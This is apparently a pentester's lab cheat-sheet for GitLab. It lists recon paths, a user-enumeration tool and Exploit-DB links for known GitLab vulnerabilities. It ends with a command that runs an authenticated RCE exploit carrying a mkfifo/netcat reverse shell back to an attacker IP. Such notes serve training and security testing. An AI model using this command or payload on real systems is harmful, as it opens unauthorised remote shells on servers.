# GitLab sensitive data
/help  
/explore
/users/sign_up
# GitLab Community Edition (CE) 13.10.3 - User Enumeration
https://github.com/dpgg101/GitLabUserEnum
# Known Gitlab Vuln
GitLab 12.9.0: https://www.exploit-db.com/exploits/48431  
GitLab 11.4.7: https://www.exploit-db.com/exploits/49257  
GitLab Community Edition 13.10.3: https://www.exploit-db.com/exploits/49821  
GitLab Community Edition 13.9.3: https://www.exploit-db.com/exploits/49944  
GitLab Community Edition 13.10.2: https://www.exploit-db.com/exploits/49951

# Gitlab Authenticated RCE
version 13.10.2 and lower  
https://www.exploit-db.com/exploits/49951
```
python3 gitlab_13_10_2_rce.py -t http://gitlab.inlanefreight.local:8081 -u mrb3n -p password1 -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.14.15 8443 >/tmp/f '
```
